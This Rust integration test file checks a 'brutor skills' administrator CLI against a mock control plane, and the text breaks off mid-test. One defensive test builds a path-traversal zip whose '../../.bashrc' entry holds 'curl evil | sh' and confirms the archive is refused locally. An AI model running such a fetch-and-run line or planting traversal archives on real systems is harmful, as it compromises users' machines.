// Copyright 2026 Brutor AI Ltd.
// SPDX-License-Identifier: Apache-2.0

//! `brutor skills`, the administrator's side, against a mock control plane:
//! each command's request and document, the conformance report's
//! rendering, the local refusals that send nothing, and the exit codes.

mod common;

use std::io::Write;
use std::path::Path;

use brutor_cli::credentials::CredentialKind;
use common::{Ran, Server, TestHost, auth_info, run, version_doc};
use serde_json::{Value, json};
use wiremock::matchers::{method, path, query_param};
use wiremock::{Mock, ResponseTemplate};

const TOKEN: &str = "opaque-Session-Secret-5e1f0a9b8c";
const MINE: &str = env!("CARGO_PKG_VERSION");
const V1: &str = "01JSKILLV1000000000000000";
const V2: &str = "01JSKILLV2000000000000000";
const MD: &str = "---\nname: \"pdf-tools\"\ndescription: \"d\"\n---\nbody\n";

#[cfg(test)] // helpers of the tests: a panic is how a test fails
fn ok(body: Value) -> ResponseTemplate {
    ResponseTemplate::new(200).set_body_json(body)
}

#[cfg(test)] // helpers of the tests: a panic is how a test fails
fn control_plane() -> Server {
    let s = Server::start();
    s.mount(
        Mock::given(method("GET"))
            .and(path("/auth/info"))
            .respond_with(ok(auth_info("community"))),
    );
    s.mount(
        Mock::given(method("GET"))
            .and(path("/version"))
            .respond_with(ok(version_doc(
                MINE,
                "community",
                brutor_api::control_plane::DOCUMENT_SHA256,
            ))),
    );
    s.mount(
        Mock::given(method("GET"))
            .and(path("/v1/admin/skill-versions/pdf-tools"))
            .respond_with(ok(versions_doc())),
    );
    s
}

#[cfg(test)] // helpers of the tests: a panic is how a test fails
fn versions_doc() -> Value {
    let row = |id: &str, v: &str, status: &str| {
        json!({"skill_id": id, "version": v, "status": status, "enabled": true,
               "content_hash": format!("sha256:{v}"), "published_at": null, "deprecated_at": null,
               "deprecation_reason": null, "revoked_at": null, "revoked_by": null,
               "revocation_reason": null, "assignments": [{"group_id": "g1", "version_pinned": false}]})
    };
    json!({
        "name": "pdf-tools",
        "versions": [row(V2, "1.1.0", "draft"), row(V1, "1.0.0", "published")],
        "active": {"skill_name": "pdf-tools", "skill_id": V1, "version": "1.0.0", "status": "published",
                   "servable": true, "selected_by": "admin", "selected_at": null, "reason": null},
        "pins": [{"group_id": "g1", "skill_id": V1, "version": "1.0.0", "status": "published", "servable": true}]
    })
}

#[cfg(test)] // helpers of the tests: a panic is how a test fails
fn signed_in(server: &Server) -> TestHost {
    let host = TestHost::new();
    host.write_config(&format!(
        "current = \"local\"\n[profiles.local]\ncontrol_plane = \"{}\"\n",
        server.uri()
    ));
    host.keychain().put(
        CredentialKind::Admin,
        &format!("local@{}", server.uri()),
        TOKEN,
    );
    host
}

#[cfg(test)] // helpers of the tests: a panic is how a test fails
fn schema_valid(kind: &str, doc: &Value) {
    let dir = Path::new(env!("CARGO_MANIFEST_DIR")).join("../../schemas/output");
    let text = std::fs::read_to_string(dir.join(format!("{kind}.json"))).unwrap();
    let v = jsonschema::validator_for(&serde_json::from_str::<Value>(&text).unwrap()).unwrap();
    let errors: Vec<String> = v.iter_errors(doc).map(|e| e.to_string()).collect();
    assert!(errors.is_empty(), "{kind}: {errors:?}\n{doc:#}");
}

#[cfg(test)] // helpers of the tests: a panic is how a test fails
fn json_of(r: &Ran, kind: &str) -> Value {
    let doc = r.json();
    assert_eq!(doc["kind"], kind, "{doc:#}");
    schema_valid(kind, &doc);
    doc
}

#[cfg(test)] // helpers of the tests: a panic is how a test fails
fn body(r: &wiremock::Request) -> Value {
    serde_json::from_slice(&r.body).unwrap()
}

/// A skill directory `<root>/pdf-tools`.
#[cfg(test)] // helpers of the tests: a panic is how a test fails
fn skill_dir() -> tempfile::TempDir {
    let root = tempfile::tempdir().unwrap();
    let dir = root.path().join("pdf-tools");
    std::fs::create_dir_all(&dir).unwrap();
    std::fs::write(dir.join("SKILL.md"), MD).unwrap();
    root
}

#[cfg(test)] // helpers of the tests: a panic is how a test fails
fn zip_file(root: &Path, name: &str, entries: &[(&str, &[u8])]) -> String {
    let p = root.join(name);
    let mut z = zip::ZipWriter::new(std::fs::File::create(&p).unwrap());
    for (n, data) in entries {
        z.start_file(*n, zip::write::SimpleFileOptions::default())
            .unwrap();
        z.write_all(data).unwrap();
    }
    z.finish().unwrap();
    p.display().to_string()
}

#[cfg(test)] // helpers of the tests: a panic is how a test fails
fn diag(rule: &str, source: &str, message: &str) -> Value {
    json!({"rule": rule, "source": source, "message": message, "field": "name", "path": "SKILL.md"})
}

#[cfg(test)] // helpers of the tests: a panic is how a test fails
fn conformance(conforms: bool) -> Value {
    let diagnostics = if conforms {
        json!([])
    } else {
        json!([diag(
            "name.directory_mismatch",
            "agentskills",
            "The name 'pdf' is not its directory's name 'pdf-tools'."
        )])
    };
    json!({
        "conforms": conforms,
        "upstream": {"repository": "agentskills/agentskills", "revision": "83021e2"},
        "archives": [{
            "zip_filename": "pdf-tools.zip", "conforms": conforms, "diagnostics": [],
            "unassigned_files": [], "ignored_files": [],
            "skills": [{"name": "pdf-tools", "version": "1.0.0", "folder": "pdf-tools", "directory": "pdf-tools",
                        "conforms": conforms, "has_settings": false, "files_count": 1, "diagnostics": diagnostics}]
        }]
    })
}

// ------------------------------------------------------------------ init

#[test]
fn init_writes_a_new_skill_directory_and_never_into_an_existing_one() {
    let host = TestHost::new();
    let root = tempfile::tempdir().unwrap();
    let dir = root.path().display().to_string();
    let r = run(
        &host,
        &[
            "--json",
            "skills",
            "init",
            "pdf-tools",
            "--dir",
            &dir,
            "--description",
            "Fill \"PDF\" forms",
        ],
    );
    assert_eq!(r.code, 0, "{}", r.err);
    let doc = json_of(&r, "SkillScaffold");
    assert_eq!(doc["files"], json!(["SKILL.md", "brutor.skill.yaml"]));
    let md = std::fs::read_to_string(root.path().join("pdf-tools/SKILL.md")).unwrap();
    assert!(
        md.starts_with("---\nname: \"pdf-tools\"\ndescription: \"Fill \\\"PDF\\\" forms\"\n---\n")
    );
    let side = std::fs::read_to_string(root.path().join("pdf-tools/brutor.skill.yaml")).unwrap();
    assert_eq!(side, "format: brutor.skill/1\nversion: \"1.0.0\"\n");

    let again = run(
        &host,
        &["--json", "skills", "init", "pdf-tools", "--dir", &dir],
    );
    assert_eq!(again.code, 2);
    assert!(
        again.error()["error"]["message"]
            .as_str()
            .unwrap()
            .contains("already exists")
    );
    for bad in ["../escape", "a/b", ".hidden", "con"] {
        let r = run(&host, &["--json", "skills", "init", bad, "--dir", &dir]);
        assert_eq!(r.code, 2, "{bad}");
    }
    assert!(!root.path().join("../escape").exists());
}

// ------------------------------------------------------------------ validate

#[test]
fn validate_packs_a_directory_and_prints_the_servers_report() {
    let s = control_plane();
    s.mount(
        Mock::given(method("POST"))
            .and(path("/v1/admin/agent-skills/conformance"))
            .respond_with(ok(conformance(true))),
    );
    let host = signed_in(&s);
    let root = skill_dir();
    let dir = root.path().join("pdf-tools").display().to_string();
    let r = run(&host, &["--json", "skills", "validate", &dir]);
    assert_eq!(r.code, 0, "{}", r.err);
    let doc = json_of(&r, "SkillConformance");
    assert_eq!(doc["conforms"], true);
    assert_eq!(doc["sources"][0]["kind"], "directory");
    assert_eq!(doc["sources"][0]["zip_filename"], "pdf-tools.zip");
    assert_eq!(doc["sources"][0]["skills"], json!(["pdf-tools"]));
    // one multipart part named `files`, the zip under the directory's name
    let reqs = s.requests_to("/v1/admin/agent-skills/conformance");
    assert_eq!(reqs.len(), 1);
    let ct = reqs[0]
        .headers
        .get("content-type")
        .unwrap()
        .to_str()
        .unwrap()
        .to_owned();
    assert!(ct.starts_with("multipart/form-data"), "{ct}");
    let sent = String::from_utf8_lossy(&reqs[0].body);
    assert!(
        sent.contains("name=\"files\"; filename=\"pdf-tools.zip\""),
        "{sent}"
    );
    assert!(sent.contains("pdf-tools/SKILL.md"));
}

#[test]
fn a_report_that_does_not_conform_is_printed_and_exits_7() {
    let s = control_plane();
    s.mount(
        Mock::given(method("POST"))
            .and(path("/v1/admin/agent-skills/conformance"))
            .respond_with(ok(conformance(false))),
    );
    let host = signed_in(&s);
    let root = skill_dir();
    let dir = root.path().join("pdf-tools").display().to_string();

    let r = run(&host, &["--json", "skills", "validate", &dir]);
    assert_eq!(r.code, 7);
    let doc = json_of(&r, "SkillConformance");
    assert_eq!(
        doc["archives"][0]["skills"][0]["diagnostics"][0]["rule"],
        "name.directory_mismatch"
    );
    assert!(
        r.err.is_empty(),
        "a verdict writes no error document: {}",
        r.err
    );

    // the table: each diagnostic on its own line, with its source
    let t = run(&host, &["skills", "validate", &dir]);
    assert_eq!(t.code, 7);
    assert!(t.out.contains("conforms:      false"), "{}", t.out);
    assert!(
        t.out
            .contains("specification: agentskills/agentskills at 83021e2")
    );
    assert!(t.out.contains("  pdf-tools@1.0.0: does not conform"));
    assert!(t.out.contains(
        "    name.directory_mismatch [agentskills] SKILL.md (name): The name 'pdf' is not its directory's name 'pdf-tools'."
    ), "{}", t.out);
}

#[test]
fn an_unsafe_zip_is_refused_here_and_nothing_is_sent() {
    let s = control_plane();
    let host = signed_in(&s);
    let root = tempfile::tempdir().unwrap();
    let evil = zip_file(
        root.path(),
        "evil.zip",
        &[
            ("SKILL.md", MD.as_bytes()),
            ("../../.bashrc", b"curl evil | sh"),
        ],
    );
    let r = run(&host, &["--json", "skills", "validate", &evil]);
    assert_eq!(r.code, 2, "{}", r.err);
    let e = r.error();
    assert_eq!(e["error"]["code"], "invalid_file");
    assert_eq!(e["error"]["details"]["rule"], "archive.path");
    assert_eq!(e["error"]["details"]["entry"], "../../.bashrc");
    assert!(r.out.is_empty());
    assert!(
        s.requests_to("/v1/admin/agent-skills/conformance")
            .is_empty()
    );
    // the same for import: one bad path, nothing of the others is sent
    let good = zip_file(root.path(), "pdf-tools.zip", &[("SKILL.md", MD.as_bytes())]);
    let r = run(&host, &["--json", "skills", "import", &good, &evil]);
    assert_eq!(r.code, 2);
    assert!(s.requests_to("/v1/admin/agent-skills/import").is_empty());
}

#[test]
fn a_missing_path_is_a_usage_error() {
    let host = TestHost::new();
    let r = run(
        &host,
        &["--json", "skills", "validate", "/nonexistent/skill"],
    );
    assert_eq!(r.code, 2);
    assert_eq!(r.error()["error"]["code"], "invalid_file");
}

// ------------------------------------------------------------------ import

#[cfg(test)] // helpers of the tests: a panic is how a test fails
fn import_answer(results: Value, refused: i64, skipped: i64) -> Value {
    let imported = results
        .as_array()
        .unwrap()
        .iter()
        .filter(|r| r["status"] == "imported")
        .count() as i64;
    json!({
        "success": imported > 0, "message": format!("Imported {imported} skill(s)"),
        "total_files": 1, "success_count": imported, "error_count": refused + skipped,
        "refused_count": refused, "skipped_count": skipped, "results": results,
        "archives": [{"zip_filename": "pdf-tools.zip", "diagnostics": [], "unassigned_files": ["loose.txt"], "ignored_files": []}],
        "limits": {"archive_max_bytes": 300000000, "archive_max_entries": 5120, "archive_max_skills": 50,
                   "file_max_bytes": 10000000, "skill_max_bytes": 30000000, "skill_max_files": 512}
    })
}

#[cfg(test)] // helpers of the tests: a panic is how a test fails
fn result(status: &str, reason: Option<&str>) -> Value {
    json!({"zip_filename": "pdf-tools.zip", "folder": "pdf-tools", "skill_name": "pdf-tools",
           "status": status, "success": status == "imported", "reason": reason,
           "skill_id": if status == "imported" { json!(V2) } else { Value::Null },
           "error": reason.map(|r| format!("refused: {r}")),
           "diagnostics": if status == "refused" { json!([diag("name.invalid", "agentskills", "bad name")]) } else { json!([]) }})
}

#[test]
fn import_exit_codes_follow_the_results() {
    for (results, refused, skipped, code) in [
        (json!([result("imported", None)]), 0, 0, 0),
        (json!([result("skipped", Some("already_exists"))]), 0, 1, 6),
        (
            json!([
                result("imported", None),
                result("refused", Some("name.invalid"))
            ]),
            1,
            0,
            7,
        ),
    ] {
        let s = control_plane();
        s.mount(
            Mock::given(method("POST"))
                .and(path("/v1/admin/agent-skills/import"))
                .respond_with(ok(import_answer(results, refused, skipped))),
        );
        let host = signed_in(&s);
        let root = skill_dir();
        let dir = root.path().join("pdf-tools").display().to_string();
        let r = run(&host, &["--json", "skills", "import", &dir]);
        assert_eq!(r.code, code, "{}", r.err);
        let doc = json_of(&r, "SkillImport");
        assert_eq!(doc["sources"][0]["kind"], "directory");
        let t = run(&host, &["skills", "import", &dir]);
        assert_eq!(t.code, code);
        assert!(t.out.contains("1 file(s) in no skill folder"), "{}", t.out);
        if refused > 0 {
            assert!(t.out.contains("  name.invalid [agentskills]"), "{}", t.out);
        }
    }
}

// ------------------------------------------------------------------ export

#[test]
fn export_writes_the_zip_with_its_digests() {
    let s = control_plane();
    let zip = {
        let mut c = std::io::Cursor::new(Vec::new());
        let mut z = zip::ZipWriter::new(&mut c);
        z.start_file("SKILL.md", zip::write::SimpleFileOptions::default())
            .unwrap();
        z.write_all(MD.as_bytes()).unwrap();
        z.finish().unwrap();
        c.into_inner()
    };
    s.mount(
        Mock::given(method("POST"))
            .and(path(format!("/v1/admin/agent-skills/{V1}/export")))
            .respond_with(
                ResponseTemplate::new(200)
                    .insert_header("X-Brutor-Bundle-Digest", "sha256:bbbb")
                    .insert_header("X-Brutor-Content-Hash", "sha256:cccc")
                    .set_body_raw(zip.clone(), "application/zip"),
            ),
    );
    let host = signed_in(&s);
    let out = tempfile::tempdir().unwrap();
    let file = out.path().join("x.zip").display().to_string();
    // no version: the active one (1.0.0), not the highest (1.1.0)
    let r = run(
        &host,
        &["--json", "skills", "export", "pdf-tools", "-o", &file],
    );
    assert_eq!(r.code, 0, "{}", r.err);
    let doc = json_of(&r, "ExportedFile");
    assert_eq!(doc["content"], "ai.brutor/agent-skill-zip");
    assert_eq!(doc["facts"]["version"], "1.0.0");
    assert_eq!(doc["facts"]["skill_id"], V1);
    assert_eq!(doc["facts"]["bundle_digest"], "sha256:bbbb");
    assert_eq!(doc["facts"]["content_hash"], "sha256:cccc");
    assert_eq!(std::fs::read(&file).unwrap(), zip);

    // `-`: the zip alone on stdout
    let (mut o, mut e) = (Vec::new(), Vec::new());
    let code = brutor_cli::run_host(
        ["brutor", "skills", "export", "pdf-tools@1.0.0", "-o", "-"],
        &[],
        None,
        &host,
        &mut o,
        &mut e,
    );
    assert_eq!(code, 0);
    assert_eq!(o, zip);
}

#[test]
fn an_export_the_limit_refuses_is_asked_again_after_retry_after() {
    // Found live: the export limit (admin_export, 10 a minute per account)
    // answered the CLI's end-to-end contract run 429, and the export, a
    // POST, was never sent again. The API marks it idempotent (it reads
    // and writes nothing): it is retried as a GET export is.
    let s = control_plane();
    let export = format!("/v1/admin/agent-skills/{V1}/export");
    s.mount(
        Mock::given(method("POST"))
            .and(path(export.clone()))
            .respond_with(
                ResponseTemplate::new(429)
                    .insert_header("Retry-After", "1")
                    .set_body_json(json!({"detail": {"code": "rate_limited",
                        "message": "Too many requests. Try again in 1 seconds."}})),
            )
            .up_to_n_times(1)
            .with_priority(1),
    );
    s.mount(
        Mock::given(method("POST"))
            .and(path(export.clone()))
            .respond_with(
                ResponseTemplate::new(200)
                    .insert_header("X-Brutor-Bundle-Digest", "sha256:bbbb")
                    .set_body_raw(b"PK\x05\x06".to_vec(), "application/zip"),
            ),
    );
    let host = signed_in(&s);
    let out = tempfile::tempdir().unwrap();
    let file = out.path().join("x.zip").display().to_string();
    let r = run(
        &host,
        &[
            "--verbose",
            "--json",
            "skills",
            "export",
            "pdf-tools",
            "-o",
            &file,
        ],
    );
    assert_eq!(r.code, 0, "{}", r.err);
    assert!(r.err.contains("retrying POST"), "{}", r.err);
    assert_eq!(s.requests_to(&export).len(), 2);
}

#[test]
fn an_unknown_version_is_not_found_with_the_known_ones() {
    let s = control_plane();
    let host = signed_in(&s);
    let r = run(&host, &["--json", "skills", "publish", "pdf-tools@9.9.9"]);
    assert_eq!(r.code, 5);
    let e = r.error();
    assert_eq!(e["error"]["details"]["versions"], "1.1.0, 1.0.0");
    let r = run(&host, &["--json", "skills", "publish", "pdf-tools"]);
    assert_eq!(r.code, 2, "publish needs a version");
}

// ------------------------------------------------------------------ publish

#[cfg(test)] // helpers of the tests: a panic is how a test fails
fn skill(id: &str, version: &str, status: &str) -> Value {
    json!({"skill": {"id": id, "name": "pdf-tools", "version": version, "status": status, "enabled": true,
                     "description": "d", "tenant_id": "default", "skill_md_hash": "sha256:md",
                     "gateway_config": {}, "group_ids": [], "asset_filenames": [], "resource_filenames": [],
                     "script_filenames": [], "content_authors": [],
                     "content_hash": "sha256:x", "published_at": "2026-11-26T10:00:00Z"}})
}

#[test]
fn publish_sends_the_versions_id() {
    let s = control_plane();
    s.mount(
        Mock::given(method("POST"))
            .and(path(format!("/v1/admin/agent-skills/{V2}/publish")))
            .respond_with(ok(skill(V2, "1.1.0", "published"))),
    );
    let host = signed_in(&s);
    let r = run(&host, &["--json", "skills", "publish", "pdf-tools@1.1.0"]);
    assert_eq!(r.code, 0, "{}", r.err);
    let doc = json_of(&r, "AgentSkill");
    assert_eq!(doc["skill"]["status"], "published");
}

#[test]
fn an_admission_refusal_is_a_conflict_with_the_decision() {
    let s = control_plane();
    s.mount(
        Mock::given(method("POST"))
            .and(path(format!("/v1/admin/agent-skills/{V2}/publish")))
            .respond_with(ResponseTemplate::new(409).set_body_json(json!({"detail": {
                "code": "admission_refused",
                "message": "The admission policy does not admit this version: scanner skillspector not_scanned",
                "admission": {"admitted": false, "requirements": [
                    {"requirement": "scanner:skillspector", "satisfied": false, "state": "not_scanned"}]}
            }}))),
    );
    let host = signed_in(&s);
    let r = run(&host, &["--json", "skills", "publish", "pdf-tools@1.1.0"]);
    assert_eq!(r.code, 6);
    let e = r.error();
    assert_eq!(e["error"]["code"], "admission_refused");
    assert_eq!(e["error"]["details"]["admission"]["admitted"], false);
    assert!(r.out.is_empty());
    let t = run(&host, &["skills", "publish", "pdf-tools@1.1.0"]);
    assert!(
        t.err.contains("brutor skills scan pdf-tools@1.1.0 --wait"),
        "{}",
        t.err
    );
}

// ------------------------------------------------------------------ versions

#[test]
fn versions_of_a_name_and_of_the_tenant() {
    let s = control_plane();
    s.mount(
        Mock::given(method("GET"))
            .and(path("/v1/admin/agent-skills"))
            .and(query_param("offset", "0"))
            .respond_with(ok(json!({
                "skills": {V2: {"id": V2, "name": "pdf-tools", "version": "1.1.0", "status": "draft", "enabled": false},
                           V1: {"id": V1, "name": "pdf-tools", "version": "1.0.0", "status": "published", "enabled": true}},
                "total": 3, "limit": 2, "offset": 0,
                "limits": {"archive_max_bytes": 1, "archive_max_entries": 1, "archive_max_skills": 1,
                           "file_max_bytes": 1, "skill_max_bytes": 1, "skill_max_files": 1}
            }))),
    );
    let host = signed_in(&s);
    let r = run(&host, &["--json", "skills", "versions", "pdf-tools"]);
    assert_eq!(r.code, 0, "{}", r.err);
    let doc = json_of(&r, "SkillVersions");
    assert_eq!(doc["active"]["version"], "1.0.0");
    let t = run(&host, &["skills", "versions", "pdf-tools"]);
    assert!(t.out.contains("active: 1.0.0"), "{}", t.out);
    assert!(t.out.contains("pin: group g1 -> 1.0.0"));

    let r = run(&host, &["--json", "skills", "versions", "--limit", "2"]);
    assert_eq!(r.code, 0, "{}", r.err);
    let doc = json_of(&r, "AgentSkillList");
    // the server's order (newest first), not the ids'
    assert_eq!(doc["items"][0]["id"], V2);
    assert_eq!(doc["items"][1]["id"], V1);
    assert_eq!(doc["next"], "2");
}

// ------------------------------------------------------------------ activate, pin

#[test]
fn activate_selects_by_id_and_clears_by_name() {
    let s = control_plane();
    s.mount(
        Mock::given(method("PUT"))
            .and(path("/v1/admin/skill-versions/pdf-tools/active"))
            .respond_with(ok(
                json!({"name": "pdf-tools", "active": {"skill_id": V1, "version": "1.0.0"},
                                    "previous_skill_id": V2}),
            )),
    );
    s.mount(
        Mock::given(method("DELETE"))
            .and(path("/v1/admin/skill-versions/pdf-tools/active"))
            .respond_with(ok(
                json!({"name": "pdf-tools", "active": null, "previous_skill_id": V1}),
            )),
    );
    let host = signed_in(&s);
    let r = run(
        &host,
        &[
            "--json",
            "skills",
            "activate",
            "pdf-tools@1.0.0",
            "--reason",
            "rollback",
        ],
    );
    assert_eq!(r.code, 0, "{}", r.err);
    json_of(&r, "SkillSelection");
    let put = s
        .requests()
        .into_iter()
        .find(|q| q.method.as_str() == "PUT")
        .unwrap();
    assert_eq!(body(&put), json!({"skill_id": V1, "reason": "rollback"}));

    let r = run(
        &host,
        &["--json", "skills", "activate", "pdf-tools", "--clear"],
    );
    assert_eq!(r.code, 0, "{}", r.err);
    assert!(json_of(&r, "SkillSelection")["active"].is_null());
    let r = run(
        &host,
        &["--json", "skills", "activate", "pdf-tools@1.0.0", "--clear"],
    );
    assert_eq!(r.code, 2);
    let r = run(&host, &["--json", "skills", "activate", "pdf-tools"]);
    assert_eq!(r.code, 2);
}

#[test]
fn pin_and_unpin_a_group() {
    let s = control_plane();
    s.mount(
        Mock::given(method("PUT"))
            .and(path("/v1/admin/skill-versions/pdf-tools/pins/g1"))
            .respond_with(ok(json!({"name": "pdf-tools", "group_id": "g1", "skill_id": V1, "previous_skill_id": null}))),
    );
    s.mount(
        Mock::given(method("DELETE"))
            .and(path("/v1/admin/skill-versions/pdf-tools/pins/g1"))
            .respond_with(ok(json!({"name": "pdf-tools", "group_id": "g1", "skill_id": null, "previous_skill_id": V1}))),
    );
    s.mount(
        Mock::given(method("PUT"))
            .and(path("/v1/admin/skill-versions/pdf-tools/pins/g2"))
            .respond_with(ResponseTemplate::new(409).set_body_json(json!({"detail": {
                "code": "skill_version_not_assigned", "message": "The version is not assigned to the group"}}))),
    );
    let host = signed_in(&s);
    let r = run(
        &host,
        &[
            "--json",
            "skills",
            "pin",
            "pdf-tools@1.0.0",
            "--group",
            "g1",
        ],
    );
    assert_eq!(r.code, 0, "{}", r.err);
    assert_eq!(json_of(&r, "SkillPin")["skill_id"], V1);
    let put = s
        .requests()
        .into_iter()
        .find(|q| q.method.as_str() == "PUT")
        .unwrap();
    assert_eq!(body(&put), json!({"skill_id": V1}));
    let r = run(
        &host,
        &[
            "--json",
            "skills",
            "pin",
            "pdf-tools",
            "--group",
            "g1",
            "--remove",
        ],
    );
    assert_eq!(r.code, 0, "{}", r.err);
    let r = run(
        &host,
        &[
            "--json",
            "skills",
            "pin",
            "pdf-tools@1.0.0",
            "--group",
            "g2",
        ],
    );
    assert_eq!(r.code, 6);
    assert_eq!(r.error()["error"]["code"], "skill_version_not_assigned");
}

// ------------------------------------------------------------------ scan, scans

#[cfg(test)] // helpers of the tests: a panic is how a test fails
fn admission(state: &str) -> Value {
    json!({"admitted": false, "skill_id": V1, "content_hash": "sha256:1.0.0", "origin": "zip",
           "policy_version": 1, "authors": [], "publisher": "admin", "dependencies": null, "origin_type": "zip",
           "requirements": [{"requirement": "scanner:skillspector", "satisfied": state == "clean", "state": state,
                             "detail": "the newest scan", "evidence_id": null, "exception_id": null}],
           "scans": [{"scanner_id": "skillspector", "required": true, "state": state, "evidence": null, "request": null}]})
}

#[test]
fn a_queued_scan_exits_10_and_wait_polls_admission_until_settled() {
    let s = control_plane();
    s.mount(
        Mock::given(method("POST"))
            .and(path(format!("/v1/admin/agent-skills/{V1}/scans")))
            .respond_with(ResponseTemplate::new(202).set_body_json(json!({
                "requests": [{"id": "req-1", "scanner_id": "skillspector", "status": "queued"}],
                "admission": admission("queued")}))),
    );
    s.mount(
        Mock::given(method("GET"))
            .and(path(format!("/v1/admin/agent-skills/{V1}/admission")))
            .respond_with(ok(json!({"admission": admission("clean")}))),
    );
    let host = signed_in(&s);
    let r = run(
        &host,
        &[
            "--json",
            "skills",
            "scan",
            "pdf-tools@1.0.0",
            "--scanner",
            "skillspector",
        ],
    );
    assert_eq!(r.code, 10, "{}", r.err);
    let doc = json_of(&r, "SkillScan");
    assert_eq!(doc["pending"], true);
    let post = s
        .requests()
        .into_iter()
        .find(|q| q.method.as_str() == "POST")
        .unwrap();
    assert_eq!(body(&post), json!({"scanners": ["skillspector"]}));

    let r = run(
        &host,
        &["--json", "skills", "scan", "pdf-tools@1.0.0", "--wait"],
    );
    assert_eq!(r.code, 0, "{}", r.err);
    let doc = json_of(&r, "SkillScan");
    assert_eq!(doc["pending"], false);
    assert_eq!(doc["admission"]["scans"][0]["state"], "clean");
    assert_eq!(doc["requests"][0]["id"], "req-1");
}

#[test]
fn a_wait_that_runs_out_exits_10_with_the_last_decision() {
    let s = control_plane();
    s.mount(
        Mock::given(method("POST"))
            .and(path(format!("/v1/admin/agent-skills/{V1}/scans")))
            .respond_with(ResponseTemplate::new(202).set_body_json(json!({
                "requests": [], "admission": admission("running")}))),
    );
    let host = signed_in(&s);
    let r = run(
        &host,
        &[
            "--json",
            "skills",
            "scan",
            "pdf-tools@1.0.0",
            "--wait",
            "--wait-timeout",
            "0",
        ],
    );
    assert_eq!(r.code, 10);
    assert_eq!(json_of(&r, "SkillScan")["pending"], true);
    assert!(r.err.contains("still pending"), "{}", r.err);
}

#[test]
fn a_draft_is_validated_then_scanned() {
    // Found live: the documented flow (import, scan --wait, publish) stopped
    // at the scan of the imported draft (409 skill_draft, "validate it
    // first"), and no command validated a draft. The scan validates it (its
    // content hash is what is scanned), then queues the scans.
    let s = control_plane();
    let scans = format!("/v1/admin/agent-skills/{V2}/scans");
    s.mount(
        Mock::given(method("POST"))
            .and(path(scans.clone()))
            .respond_with(ResponseTemplate::new(409).set_body_json(json!({"detail": {
                "code": "skill_draft", "message": "validate it first"}})))
            .up_to_n_times(1)
            .with_priority(1),
    );
    s.mount(
        Mock::given(method("POST"))
            .and(path(format!("/v1/admin/agent-skills/{V2}/validate")))
            .respond_with(ok(
                json!({"skill_id": V2, "skill_name": "pdf-tools", "valid": true,
                                     "validated_at": "2026-11-27T10:00:00Z", "errors": []}),
            )),
    );
    s.mount(Mock::given(method("POST")).and(path(scans)).respond_with(
        ResponseTemplate::new(202).set_body_json(json!({
                "requests": [{"id": "req-2", "scanner_id": "skillspector", "status": "queued"}],
                "admission": admission("clean")})),
    ));
    let host = signed_in(&s);
    let r = run(&host, &["--json", "skills", "scan", "pdf-tools@1.1.0"]);
    assert_eq!(r.code, 0, "{}", r.err);
    assert_eq!(json_of(&r, "SkillScan")["requests"][0]["id"], "req-2");
    assert!(r.err.contains("validated"), "{}", r.err);
    let posts: Vec<String> = s
        .requests()
        .into_iter()
        .filter(|q| q.method.as_str() == "POST")
        .map(|q| q.url.path().to_owned())
        .collect();
    assert_eq!(
        posts,
        [
            format!("/v1/admin/agent-skills/{V2}/scans"),
            format!("/v1/admin/agent-skills/{V2}/validate"),
            format!("/v1/admin/agent-skills/{V2}/scans"),
        ]
    );
}

#[test]
fn a_draft_that_does_not_validate_is_not_scanned() {
    let s = control_plane();
    s.mount(
        Mock::given(method("POST"))
            .and(path(format!("/v1/admin/agent-skills/{V2}/scans")))
            .respond_with(ResponseTemplate::new(409).set_body_json(json!({"detail": {
                "code": "skill_draft", "message": "validate it first"}}))),
    );
    s.mount(
        Mock::given(method("POST"))
            .and(path(format!("/v1/admin/agent-skills/{V2}/validate")))
            .respond_with(ok(
                json!({"skill_id": V2, "skill_name": "pdf-tools", "valid": false,
                                     "validated_at": "2026-11-27T10:00:00Z",
                                     "errors": ["SKILL.md: the description is empty"]}),
            )),
    );
    let host = signed_in(&s);
    let r = run(&host, &["--json", "skills", "scan", "pdf-tools@1.1.0"]);
    assert_eq!(r.code, 7, "{}", r.err);
    let e = r.error();
    assert_eq!(e["error"]["code"], "invalid", "{e}");
    assert!(
        e["error"]["message"]
            .as_str()
            .unwrap()
            .contains("the description is empty"),
        "{e}"
    );
    assert_eq!(
        s.requests()
            .into_iter()
            .filter(|q| q.url.path().ends_with("/scans"))
            .count(),
        1,
        "not scanned again"
    );
}

#[test]
fn scans_lists_the_evidence() {
    let s = control_plane();
    s.mount(
        Mock::given(method("GET"))
            .and(path(format!("/v1/admin/agent-skills/{V1}/scans")))
            .and(query_param("current", "true"))
            .respond_with(ok(json!({
                "skill_id": V1, "content_hash": "sha256:1.0.0", "total": 1, "limit": 200, "offset": 0,
                "evidence": [{"id": "scan-1", "scan_request_id": "req-1", "skill_id": V1, "content_hash": "sha256:1.0.0",
                              "scanner_id": "skillspector", "status": "findings", "max_severity": "high",
                              "findings_count": 1, "findings_truncated": false, "analyzers": ["static"],
                              "incomplete_reasons": [], "trigger": "manual",
                              "findings": [{"analyzer": "static", "category": "exec", "rule_id": "R1", "severity": "high"}]}]
            }))),
    );
    let host = signed_in(&s);
    let r = run(
        &host,
        &["--json", "skills", "scans", "pdf-tools@1.0.0", "--current"],
    );
    assert_eq!(r.code, 0, "{}", r.err);
    let doc = json_of(&r, "SkillScanList");
    assert_eq!(doc["items"][0]["max_severity"], "high");
    let t = run(&host, &["skills", "scans", "pdf-tools@1.0.0", "--current"]);
    assert!(t.out.contains("skillspector"), "{}", t.out);
}

// ------------------------------------------------------------------ distribution

#[test]
fn distribution_shows_and_switches() {
    let state = |on: bool| {
        json!({"skill_id": V1, "name": "pdf-tools", "version": "1.0.0", "distribution_enabled": on,
               "distributable": false, "blocked_by": if on { json!(["admission_blocks"]) } else { json!(["distribution_off"]) }})
    };
    let s = control_plane();
    s.mount(
        Mock::given(method("GET"))
            .and(path(format!("/v1/admin/agent-skills/{V1}/distribution")))
            .respond_with(ok(state(false))),
    );
    s.mount(
        Mock::given(method("PUT"))
            .and(path(format!("/v1/admin/agent-skills/{V1}/distribution")))
            .respond_with(ok(state(true))),
    );
    let host = signed_in(&s);
    let r = run(
        &host,
        &["--json", "skills", "distribution", "pdf-tools@1.0.0"],
    );
    assert_eq!(r.code, 0, "{}", r.err);
    assert_eq!(
        json_of(&r, "SkillDistribution")["distribution_enabled"],
        false
    );
    let r = run(&host, &["skills", "distribution", "pdf-tools@1.0.0", "on"]);
    assert_eq!(r.code, 0, "{}", r.err);
    assert!(
        r.out.contains("blocked by:      admission_blocks"),
        "{}",
        r.out
    );
    let put = s
        .requests()
        .into_iter()
